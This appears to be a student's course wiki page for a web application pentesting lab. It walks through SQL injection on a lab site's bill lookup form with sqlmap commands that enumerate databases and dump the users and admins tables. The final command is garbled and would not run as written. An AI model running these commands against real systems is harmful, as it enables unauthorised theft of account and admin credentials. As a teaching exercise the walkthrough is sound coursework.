## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-11-%E2%80%90-Pentesting-Web-Applications)

### 1. Login as Marcus Holloway and type anything in the bill lookup search
<img width="947" height="705" alt="image" src="https://github.com/user-attachments/assets/866efd7a-6ae3-4d9c-be07-2f0a5e9f1bc6" />

### 2. Save the item as request.txt
<img width="1012" height="662" alt="image" src="https://github.com/user-attachments/assets/fdcb4722-4c49-44f5-9e1c-e3abe7bb2ce1" />

### 3. Run SQL map

```
sqlmap -r ~/request.txt --batch --dbs
```
<img width="915" height="465" alt="image" src="https://github.com/user-attachments/assets/9c509b8e-3ae7-4ac2-97de-7f5228639438" />

### 4. Dump the electra database tables
```
sqlmap -r ~/Desktop/request.txt --batch -D electra --tables
```
<img width="919" height="319" alt="image" src="https://github.com/user-attachments/assets/c7c73984-697f-4272-a2d4-55aae35a67e6" />


### 5. Dump the user tables

```
sqlmap -r ~/Desktop/request.txt --batch -D electra -T users --dump
```
<img width="931" height="708" alt="image" src="https://github.com/user-attachments/assets/3b847346-8107-44f1-96e8-6c94f36bc384" />

### Dump admins table
```
sqlmap -r ~/Desktop/request.txt --batch -D electra -T admins --dump
```
<img width="1337" height="279" alt="image" src="https://github.com/user-attachments/assets/ffbc21d2-2b41-4b19-89e2-bbe6bc071791" />

### Using SQL map with the URL
* In bill lookup search 1

* Run the following in a terminal: 
```
http://192.168.77.80/quick/check?connection=1" --batch \ --technique=B --dbms=mysql -D electra -T admins --dump
```

<img width="754" height="278" alt="image" src="https://github.com/user-attachments/assets/8b4528a5-fad9-48a0-b168-00b6f05e48a5" />


***
<img width="525" height="155" alt="image" src="https://github.com/user-attachments/assets/99cd4adf-bb7f-480a-ad50-60de2b298e17" />






